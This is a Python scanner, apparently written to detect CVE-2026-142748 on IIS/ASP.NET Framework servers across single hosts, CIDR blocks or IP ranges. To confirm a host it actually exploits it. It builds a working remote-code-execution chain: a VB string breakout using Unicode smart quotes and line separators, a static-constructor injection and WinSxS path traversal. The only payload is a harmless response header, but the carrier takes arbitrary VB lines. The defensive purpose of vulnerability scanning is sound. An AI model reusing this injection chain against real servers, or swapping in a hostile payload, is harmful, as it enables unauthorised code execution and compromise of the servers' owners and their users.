#!/usr/bin/env python3
"""
 _   _                           ___ ___ ____
| \ | | ___ _ __ ___   ___  ___|_ _|_ _/ ___|
|  \| |/ _ \ '_ ` _ \ / _ \/ __|| | | |\___ \\
| |\  |  __/ | | | | |  __/\__ \| | | | ___) |
|_| \_|\___|_| |_| |_|\___||___/___|___|____/

CVE-2026-142748  |  By August Vansickle

NemesIIS (CVE-2026-142748) exposure scanner - self-contained, no exploit kit.
Single-file, stdlib-only. Confirms CVE-2026-142748 on IIS / ASP.NET Framework
hosts by a SAFE execution oracle: the only injected VB sets a random response
header (X-Nemesiis) and ends the request. There is NO command, shell, file-write,
or marker-drop capability in this file by design.

Verdicts: CONFIRMED_VULNERABLE, IN_SCOPE_UNCONFIRMED, OUT_OF_SCOPE, UNREACHABLE.

Usage
-----
  ./nemesiis_scanner.py http://host
  ./nemesiis_scanner.py 10.0.0.0/24 --fast -c 50
  ./nemesiis_scanner.py 10.0.0.1-20 --port 8080
  cat targets.txt | ./nemesiis_scanner.py

(Lab copy: LS/SMART written as \\u escapes so they survive copy/paste.)
"""
import argparse
import concurrent.futures
import csv as csvmod
import ipaddress
import json
import random
import re
import socket
import ssl
import string
import sys
import urllib.parse
from pathlib import Path

# --- carrier constants -------------------------------------------------------
SMART = "\u201d"                # U+201D right double quote: closes the VB string
LS = "\u2028"                   # U+2028 line separator: VB line terminator
DEFAULT_MULTIDOT_COUNTS = (8, 12, 16)

DEFAULT_WINSXS = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
]

COMPONENT_RE = re.compile(r"^[A-Za-z0-9_.-]{1,180}$")


# --- HTTP (raw, so the literal carrier bytes are preserved) ------------------
class Response:
    def __init__(self, raw):
        self.raw = raw
        head, _, self.body = raw.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        try:
            self.status = int(lines[0].split()[1])
        except Exception:
            self.status = 0
        self.headers = {}
        for line in lines[1:]:
            key, sep, value = line.partition(b":")
            if sep:
                self.headers[key.decode("latin1").lower()] = value.strip().decode("latin1")
        if "chunked" in self.headers.get("transfer-encoding", "").lower():
            self.body = decode_chunked(self.body)

    def text(self):
        return self.body.decode("utf-8", "replace")


def decode_chunked(body):
    out = bytearray()
    while body:
        line, sep, body = body.partition(b"\r\n")
        if not sep:
            break
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            break
        if size == 0 or len(body) < size + 2:
            break
        out.extend(body[:size])
        body = body[size + 2:]
    return bytes(out)


def raw_request(parsed, target, timeout=12.0):
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    sock = socket.create_connection((parsed.hostname, port), timeout=timeout)
    sock.settimeout(timeout)
    if parsed.scheme == "https":
        sock = ssl._create_unverified_context().wrap_socket(sock, server_hostname=parsed.hostname)
    host = parsed.hostname if parsed.port is None else f"{parsed.hostname}:{parsed.port}"
    wire = (f"GET {target} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n").encode("latin1")
    sock.sendall(wire)
    out = bytearray()
    try:
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            out.extend(chunk)
    except socket.timeout:
        pass
    finally:
        sock.close()
    return Response(bytes(out))


# --- benign marker carrier (detection only; no command channel) --------------
def vb_string_compact(value):
    """VB string expression with path-sensitive chars emitted via Chr()."""
    unsafe = set('"\\/%#?:*<>|') | {SMART, "\u201c", "\u201e", "\uff02", "\r", "\n"}
    pieces, plain = [], []

    def flush():
        if plain:
            pieces.append(SMART + "".join(plain) + SMART)
            plain.clear()

    for char in value:
        if char in unsafe or ord(char) < 32 or ord(char) > 126:
            flush()
            if char == "\n":
                pieces.extend(("Chr(13)", "Chr(10)"))
            else:
                pieces.append(f"Chr({ord(char)})")
        else:
            plain.append(char)
    flush()
    return "&".join(pieces) if pieces else SMART + SMART


def marker_lines(nonce):
    """The ONLY injected VB this tool can emit: set a response header and end."""
    return [
        "Dim r=HttpContext.Current.Response",
        "r.Headers(" + vb_string_compact("X-Nemesiis") + ")=" + vb_string_compact(nonce),
        "r.End",
    ]


def stock_payload(lines):
    """VB type-initializer breakout used by the application-independent chain."""
    suffix = "".join(random.choice(string.ascii_uppercase) for _ in range(5))
    return (
        ":" + SMART + ",1)" + LS + "#If P=0" + LS + "End Sub" + LS
        + "Shared Sub New" + LS + LS.join(lines) + LS + "End Sub" + LS
        + f"Sub R{suffix}(__ctrl)" + LS + "#Const P=1" + LS + "#EndIf" + LS + "'"
    )


def stock_carrier_path(component, winsxs_component, multidots=8):
    if not re.fullmatch(r"[A-Za-z0-9_.-]{1,180}", winsxs_component):
        raise ValueError("invalid WinSxS component")
    if len(component) > 250:
        raise ValueError("payload too long")
    quoted = urllib.parse.quote(component, safe=",()':")
    if not 3 <= multidots <= 40:
        raise ValueError("multidot count must be 3..40")
    triples = "/".join(["..."] * multidots)
    parent_count = multidots + 6
    promoted = "\\.." * parent_count
    return (
        f"/(X(A))/{quoted}/{triples}/Windows/WinSxS/{winsxs_component}/default.aspx/"
        + ("s" * (parent_count * 3)) + "/..?" + promoted + "?x"
    )


def send_marker(parsed, winsxs_component, nonce, timeout, multidots):
    component = stock_payload(marker_lines(nonce))
    path = stock_carrier_path(component, winsxs_component, multidots)
    return raw_request(parsed, path, timeout)


def load_winsxs_components(path):
    values = []
    try:
        lines = Path(path).read_text(encoding="utf-8").splitlines()
    except (OSError, UnicodeError) as error:
        raise ValueError(f"cannot read WinSxS corpus {path!r}: {error}") from error
    for n, line in enumerate(lines, 1):
        value = line.partition("#")[0].strip()
        if not value:
            continue
        if not COMPONENT_RE.match(value):
            raise ValueError(f"invalid WinSxS component at {path}:{n}")
        if value not in values:
            values.append(value)
    if not values:
        raise ValueError(f"WinSxS corpus {path!r} contains no component names")
    return values


# --- target expansion --------------------------------------------------------
def expand_hosts(token):
    token = token.strip()
    if not token:
        return []
    if "://" in token:
        return [token]
    if "/" in token:
        try:
            net = ipaddress.ip_network(token, strict=False)
            hosts = [str(h) for h in net.hosts()]
            return hosts or [str(net.network_address)]
        except ValueError:
            return [token]
    m = re.fullmatch(r"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})-(\d{1,3}(?:\.\d{1,3}\.\d{1,3}\.\d{1,3})?)", token)
    if m:
        try:
            start = ipaddress.IPv4Address(m.group(1))
            end_tok = m.group(2)
            if "." in end_tok:
                end = ipaddress.IPv4Address(end_tok)
            else:
                base = ".".join(m.group(1).split(".")[:3])
                end = ipaddress.IPv4Address(f"{base}.{end_tok}")
            if int(end) < int(start):
                start, end = end, start
            return [str(ipaddress.IPv4Address(i)) for i in range(int(start), int(end) + 1)]
        except (ValueError, ipaddress.AddressValueError):
            return [token]
    return [token]


def build_urls(host, schemes, port):
    if "://" in host:
        return [host]
    netloc = f"{host}:{port}" if port else host
    return [f"{scheme}://{netloc}/" for scheme in schemes]


# --- scan logic --------------------------------------------------------------
def fingerprint(parsed, timeout):
    ev = {"server": "", "x_powered_by": "", "x_aspnet_version": "",
          "root_status": None, "aspx_status": None, "aspnet_framework": False,
          "reachable": False}
    try:
        resp = raw_request(parsed, parsed.path or "/", timeout)
    except OSError as e:
        ev["error"] = f"{type(e).__name__}: {e}"
        return False, ev
    ev["reachable"] = True
    ev["root_status"] = resp.status
    ev["server"] = resp.headers.get("server", "")
    ev["x_powered_by"] = resp.headers.get("x-powered-by", "")
    ev["x_aspnet_version"] = resp.headers.get("x-aspnet-version", "")

    rnd = "".join(random.choice(string.ascii_lowercase) for _ in range(8))
    try:
        aspx = raw_request(parsed, f"/nemesiis-scope-{rnd}.aspx", timeout)
        ev["aspx_status"] = aspx.status
        body = aspx.text()
    except OSError:
        body = ""

    is_iis = "microsoft-iis" in ev["server"].lower()
    aspnet_fw = bool(ev["x_aspnet_version"]) or "asp.net" in ev["x_powered_by"].lower()
    if re.search(r"System\.Web\.|ASP\.NET|/aspnet_client/|Runtime Error", body, re.I):
        aspnet_fw = True
    ev["aspnet_framework"] = aspnet_fw
    return (is_iis or aspnet_fw), ev


def confirm(parsed, components, multidot_counts, timeout, retries):
    attempts = []
    for component in components:
        for dots in multidot_counts:
            for _ in range(1, retries + 1):
                nonce = "V" + "".join(random.choice(string.ascii_uppercase + string.digits)
                                      for _ in range(9))
                try:
                    resp = send_marker(parsed, component, nonce, timeout, dots)
                    status = resp.status
                    executed = resp.headers.get("x-nemesiis") == nonce
                except (ValueError, OSError) as e:
                    attempts.append({"component": component, "dots": dots,
                                     "status": 0, "error": type(e).__name__})
                    continue
                attempts.append({"component": component, "dots": dots, "status": status})
                if executed:
                    return True, {"component": component, "dots": dots,
                                  "status": status, "attempts": attempts}
                if status == 404 or status not in (0, 400, 414, 500, 502, 503, 504):
                    break
    return False, {"attempts": attempts}


def scan_one(url, components, multidot_counts, timeout, retries,
             skip_fingerprint, strict_scope=False):
    parsed = urllib.parse.urlsplit(url)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        return {"target": url, "verdict": "ERROR", "reason": "not an http(s) origin", "evidence": {}}
    if (parsed.path or "/").strip("/"):
        parsed = urllib.parse.urlsplit(f"{parsed.scheme}://{parsed.netloc}/")
    result = {"target": f"{parsed.scheme}://{parsed.netloc}/", "verdict": None,
              "reason": "", "evidence": {}}

    in_scope, fp = fingerprint(parsed, timeout)
    result["evidence"]["fingerprint"] = fp
    if not fp["reachable"]:
        result["verdict"] = "UNREACHABLE"
        result["reason"] = fp.get("error", "connection failed")
        return result

    believed_in_scope = in_scope or skip_fingerprint
    if not believed_in_scope and strict_scope:
        result["verdict"] = "OUT_OF_SCOPE"
        result["reason"] = (f"not a reachable IIS + ASP.NET Framework host "
                            f"(server={fp['server']!r}, x-powered-by={fp['x_powered_by']!r})")
        return result

    executed, ev = confirm(parsed, components, multidot_counts, timeout, retries)
    result["evidence"]["confirm"] = ev
    if executed:
        result["verdict"] = "CONFIRMED_VULNERABLE"
        prefix = "" if believed_in_scope else "fingerprint-negative host, but "
        result["reason"] = (f"{prefix}benign VB executed via {ev['component']} "
                            f"(multidots={ev['dots']}, HTTP {ev['status']})")
    elif believed_in_scope:
        result["verdict"] = "IN_SCOPE_UNCONFIRMED"
        result["reason"] = (f"IIS/ASP.NET host; {len(ev['attempts'])} probes did not execute. "
                            "NOT proof of patched - confirm with an authenticated "
                            "System.Web.dll version check.")
    else:
        result["verdict"] = "OUT_OF_SCOPE"
        result["reason"] = (f"not an IIS/ASP.NET fingerprint "
                            f"(server={fp['server']!r}, x-powered-by={fp['x_powered_by']!r}); "
                            f"soft-probed anyway, {len(ev['attempts'])} probes did not execute")
    return result


VERDICT_TAG = {
    "CONFIRMED_VULNERABLE": "[VULN]",
    "IN_SCOPE_UNCONFIRMED": "[????]",
    "OUT_OF_SCOPE":         "[----]",
    "UNREACHABLE":          "[dead]",
    "ERROR":                "[err ]",
}


def main():
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("targets", nargs="*",
                   help="URLs, IPs, CIDRs (10.0.0.0/24), or ranges (10.0.0.1-20)")
    p.add_argument("-l", "--list", help="file of targets, one per line")
    p.add_argument("-c", "--concurrency", type=int, default=10, help="parallel hosts (default: 10)")
    p.add_argument("--scheme", choices=["http", "https", "both"], default="http",
                   help="scheme for bare IP/host/CIDR targets (default: http)")
    p.add_argument("--port", type=int, default=None, help="port for bare targets")
    p.add_argument("--winsxs-list", help="external WinSxS corpus file (overrides the embedded default)")
    p.add_argument("--winsxs-component", action="append",
                   help="explicit WinSxS component to try (repeatable; overrides the corpus)")
    p.add_argument("--multidots", action="append", type=int, help="traversal depth (repeatable; default 8,12,16)")
    p.add_argument("--retries", type=int, default=2, help="retries per transient response (default: 2)")
    p.add_argument("--timeout", type=float, default=12.0)
    p.add_argument("--skip-fingerprint", action="store_true",
                   help="treat every reachable host as in scope (known IIS target, e.g. behind an LB)")
    p.add_argument("--fast", "--strict-scope", dest="strict_scope", action="store_true",
                   help="fingerprint first and skip marker probes for hosts that fail it "
                        "(--strict-scope is an alias)")
    p.add_argument("--json", help="write full results (with evidence) to this file")
    p.add_argument("--csv", help="write a flat summary to this file")
    args = p.parse_args()

    raw = list(args.targets)
    if args.list:
        raw += [l.strip() for l in Path(args.list).read_text().splitlines()
                if l.strip() and not l.strip().startswith("#")]
    if not sys.stdin.isatty():
        raw += [l.strip() for l in sys.stdin if l.strip() and not l.strip().startswith("#")]
    if not raw:
        p.error("no targets (pass URLs/IPs/CIDRs, -l FILE, or pipe them on stdin)")

    schemes = ["http", "https"] if args.scheme == "both" else [args.scheme]
    seen, targets = set(), []
    for tok in raw:
        for host in expand_hosts(tok):
            for url in build_urls(host, schemes, args.port):
                if url not in seen:
                    seen.add(url)
                    targets.append(url)
    if not targets:
        p.error("no valid targets after expansion")

    if args.winsxs_component:
        components = args.winsxs_component
    elif args.winsxs_list:
        try:
            components = load_winsxs_components(args.winsxs_list)
        except ValueError as e:
            p.error(str(e))
    else:
        components = list(DEFAULT_WINSXS)
    multidot_counts = args.multidots or list(DEFAULT_MULTIDOT_COUNTS)

    print(f"[*] scanning {len(targets)} target(s); {len(components)} components x "
          f"{len(multidot_counts)} depths; concurrency={args.concurrency}", file=sys.stderr)

    results = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.concurrency) as pool:
        futs = {pool.submit(scan_one, t, components, multidot_counts,
                            args.timeout, args.retries, args.skip_fingerprint,
                            args.strict_scope): t
                for t in targets}
        for fut in concurrent.futures.as_completed(futs):
            r = fut.result()
            results.append(r)
            print(f"{VERDICT_TAG.get(r['verdict'], '[?]')} {r['target']:40s} "
                  f"{r['verdict']:22s} {r['reason']}")

    order = {"CONFIRMED_VULNERABLE": 0, "IN_SCOPE_UNCONFIRMED": 1,
             "OUT_OF_SCOPE": 2, "UNREACHABLE": 3, "ERROR": 4}
    results.sort(key=lambda r: order.get(r["verdict"], 9))
    counts = {}
    for r in results:
        counts[r["verdict"]] = counts.get(r["verdict"], 0) + 1
    print("[*] summary: " + "  ".join(f"{k}={v}" for k, v in sorted(counts.items())), file=sys.stderr)

    if args.json:
        Path(args.json).write_text(json.dumps(results, indent=2))
        print(f"[*] JSON written: {args.json}", file=sys.stderr)
    if args.csv:
        with open(args.csv, "w", newline="") as fh:
            w = csvmod.writer(fh)
            w.writerow(["target", "verdict", "reason", "server", "x_powered_by",
                        "x_aspnet_version", "winning_component", "winning_dots"])
            for r in results:
                fp = r["evidence"].get("fingerprint", {})
                cf = r["evidence"].get("confirm", {})
                w.writerow([r["target"], r["verdict"], r["reason"], fp.get("server", ""),
                            fp.get("x_powered_by", ""), fp.get("x_aspnet_version", ""),
                            cf.get("component", ""), cf.get("dots", "")])
        print(f"[*] CSV written: {args.csv}", file=sys.stderr)

    return 0 if counts.get("CONFIRMED_VULNERABLE", 0) == 0 else 2


if __name__ == "__main__":
    sys.exit(main())
